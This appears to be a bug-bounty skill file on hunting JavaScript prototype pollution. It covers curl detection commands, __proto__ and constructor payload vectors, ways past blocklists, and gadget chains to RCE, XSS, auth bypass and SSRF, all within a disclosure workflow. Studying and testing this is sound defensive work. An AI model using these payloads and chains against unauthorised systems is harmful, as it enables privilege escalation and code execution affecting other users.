---
name: hunt-prototype-pollution
description: JS prototype pollution — __proto__, constructor, Object.assign, merge, clone. Chains to XSS, RCE, auth bypass.
---

# PROTOTYPE POLLUTION — 3 BULLETS MAX

**Core:** Inject properties into Object.prototype → affects all objects.

## DETECTION
```bash
# Basic test
curl -s -X POST "https://target.com/api/merge" -H "Content-Type: application/json" \
  -d '{"__proto__":{"isAdmin":true}}'
curl -s "https://target.com/api/users/me" | grep -i "isAdmin"
# If isAdmin=true → prototype pollution CONFIRMED
# Alternative
curl -s "https://target.com/api/user?__proto__[isAdmin]=true"
curl -s "https://target.com/api/merge?__proto__=polluted"
```

## ATTACKS
```
__proto__: {"__proto__":{"isAdmin":true}}
constructor: {"constructor":{"prototype":{"isAdmin":true}}}
merge/clone: send polluted object to server-side merge
Object.assign: pollute via Object.assign({}, userInput)
Deep merge: nested objects pollute prototype chain
```

## CHAINS
```
Prototype pollution → XSS (if polluted value in innerHTML) → ATO → Critical
Prototype pollution → auth bypass (isAdmin=true) → Critical
Prototype pollution → RCE (if server-side template rendering) → Critical
Prototype pollution → cookie poisoning → session hijack → High
```

## WHERE THE SINKS LIVE

Pollution needs a sink that recursively copies attacker keys into an existing object. Hunt for:

```
- Deep merge: lodash _.merge / _.defaultsDeep, deepmerge, merge-deep, jQuery.extend(true,...)
- Assignment helpers: Object.assign(target, input) where target is a shared/defaults object
- Query parsers: qs (extended mode), querystringparser, body-parser urlencoded
- Clone utilities used on config/profile/settings objects
- Server-side "update settings / preferences / profile" endpoints — prime targets
- Client-side: URL fragment/query copied into config objects (analytics, A/B test, i18n loaders)
```

JSON.parse alone does NOT pollute — it creates an own property named `__proto__`. The bug is always in the merge/assign step after parsing. If there is no merge, there is no bug.

## TESTING WORKFLOW

1. **Pick a canary key nobody legitimately sets.** Use a nonsense property: `polluted`, `huntpp1`, or a known observable one (`isAdmin`, `role`, `status`, `transport_url`). Never start with `toString` or `valueOf` — corrupting those can break the app for everyone.
2. **Send the payload through every input channel**, not just JSON body: query string, form body, cookies, nested JSON, arrays. Parsers differ per channel.
3. **Verify on a DIFFERENT object/request.** Re-read a fresh resource that was never in your payload (step 2 of DETECTION). Your value appearing in the *same* response is reflection, not pollution.
4. **Confirm persistence scope.** Re-check minutes later and from a second account/session. Server-side pollution lives in the process's Object.prototype until restart — it hits other users, which is exactly the impact story.
5. **Clean up if the app offers any reset path**, and record the polluted key/value in your notes so the triager can reproduce before a restart wipes it.

## PAYLOAD VECTORS

```json
{"__proto__": {"polluted": "yes"}}
{"constructor": {"prototype": {"polluted": "yes"}}}
{"a": {"__proto__": {"polluted": "yes"}}}                  // nested — reaches deep merge
{"__proto__": null, "x": 1}                                 // sanity probe, harmless
```

```
?__proto__[polluted]=yes
?__proto__.polluted=yes
?constructor[prototype][polluted]=yes
?constructor.prototype.polluted=yes
a[__proto__][polluted]=yes                                  // form-encoded
["__proto__"] as array index in JSON: {"0": "x", "__proto__": {...}} variants
```

- If `__proto__` is filtered, switch to `constructor.prototype` — many blocklists check the literal string `__proto__` only.
- If dots are split but brackets are not (or vice versa), match the parser: qs splits both; some custom parsers only split one.
- Try JSON with duplicate keys and with `__proto__` at depth 2–3; shallow-only filters miss nested pollution.
- Content-Type matters: the same endpoint may parse `application/json` safely but route form data through a vulnerable qs config.

## SERVER-SIDE vs CLIENT-SIDE

**Server-side (Node.js)** — higher value. One request pollutes every subsequent request in that process: auth checks reading defaults (`if (user.isAdmin)` where the property was never set), option objects for libraries, rate-limit and allowlist configs. Multi-tenant apps: one tenant pollutes all tenants.

**Client-side** — pollution source is usually the URL (query/fragment) merged into a config object; the sink is a *gadget*: code that later reads the polluted property and feeds `innerHTML`, `src`, `href`, or a template. Client-side PP without a gadget is a curiosity; with an HTML gadget it is DOM XSS. Enumerate gadgets by grepping the JS bundles for property reads with no own-property check, default-config patterns, and known library gadgets (older jQuery, Lodash-based templating, deparam-style parsers).

## GADGET HUNTING → RCE / XSS

Pollution alone is a primitive; the gadget decides severity.

```
- Template engines: pollute EJS `outputFunctionName` / options → code exec at render
- child_process: pollute spawn/fork options — `env` + NODE_OPTIONS, or `shell` → RCE
- Pollute `exitOnError`, `verify`, `require`-adjacent flags in library option objects
- Pollute a default URL/host property → SSRF or redirect of server-side fetches
- Pollute `innerHTML`-bound defaults / sanitizer config (`allowedTags`) → stored XSS
- Pollute session/JWT defaults (`algorithm`, `audience`) where libs read them loosely
```

Method: fingerprint the stack (headers, error pages, package names in source maps), list the libraries, then check each library's known PP gadgets and its option-object reads. Change ONE property at a time and observe behavior change — random spraying corrupts state and muddies evidence.

## FIXTURES AND CONTROLS

Pollution claims fail triage when the "proof" is the attacker's own object
echoed back. Build the control set first:

- **Canary key discipline.** Pick a key that (a) no legitimate code sets,
  (b) is observable on an unrelated object, and (c) is harmless if it
  persists: `ppcanary` with value `pp-<random>` works. Keep a second,
  behaviour-bearing key (`isAdmin`, a feature flag the app actually reads)
  in reserve for the impact step, used only after the canary confirms the
  primitive.
- **Baseline capture.** Before any payload, record a fresh object's
  serialised shape from the target (a newly created resource, a `/me`
  response, a default config dump). The after-state is only meaningful
  against this before-state.
- **Untouched-object control.** The verification request must target an
  object created *before* the payload and never referenced by it. If the
  app offers no such read, create two fixtures: pollute through fixture 1's
  endpoint, verify on fixture 2.
- **Second-session control.** Repeat the verification from a clean session
  (ideally a second account). This separates server-side prototype state
  from anything your own client, cookies, or browser storage carried over.
- **Reversibility note.** Record whether a restart, a settings reset, or a
  known cleanup endpoint clears the key. If none exists, say so in the
  report and stop after the canary — do not keep stacking properties on a
  shared prototype you cannot clean.

## WORKED EXAMPLE — FROM CANARY TO CONFIRMED SERVER-SIDE PP

```text
1. Baseline: POST /api/widgets {name:"w1"} → GET /api/widgets/w1
   → {"name":"w1","theme":"default"}            (no ppcanary anywhere)
2. Payload: PATCH /api/profile/settings
   {"__proto__":{"ppcanary":"pp-4815"}}
   → 200 (response shows only the profile's own fields — proves nothing)
3. Verify on the untouched object: GET /api/widgets/w1
   → {"name":"w1","theme":"default","ppcanary":"pp-4815"}   ← prototype hit
4. Second session, fresh login: GET /api/widgets/w1 → ppcanary present.
   Server-side, cross-user, persists in-process.
5. Impact step (one property, observed): the app reads a default
   `{"__proto__":{"ppcanary":...}}` sibling key it honours — e.g. settings
   merge also feeds the object the auth layer reads for `isAdmin`.
   Demonstrate ONLY if a real gadget read is observed; otherwise the
   report is "server-side prototype pollution, gadget not identified",
   which is still a valid, honestly-scoped finding.
6. Report immediately with the canary key/value and step 3's exchange;
   note that a restart clears it and the triager should reproduce first.
```

The discipline that matters: step 2's response was *not* treated as
evidence, the claim rests on steps 3–4, and step 5's escalation is claimed
only as far as it was observed.

## FALSE-POSITIVE TRAPS

- **Reflection**: value echoed from your own object. Always verify on an untouched object.
- **Self-pollution only**: some merges pollute the parsed object itself, not Object.prototype. Fresh-object check kills this claim.
- **Patched parsers**: modern qs/body-parser strip `__proto__` in some modes; a 200 response proves nothing either way.
- **WAF normalisation**: payload blocked or rewritten upstream — test the `constructor` route and encoding variants before concluding "not vulnerable."
- **Client test contamination**: your own browser extensions/devtools state — verify in a clean profile.

## REPORTING CHECKLIST

- [ ] Endpoint, parameter, and exact payload (all three vector forms tried noted)
- [ ] Canary property used + the fresh-object request proving Object.prototype changed
- [ ] Server-side or client-side stated; gadget identified if escalated
- [ ] Blast radius: persists across requests/users until restart — demonstrated from a second session
- [ ] Impact chain claimed only as far as demonstrated (pollution ≠ RCE without a gadget)
- [ ] Cleanup/reset performed or restart requirement flagged to the program
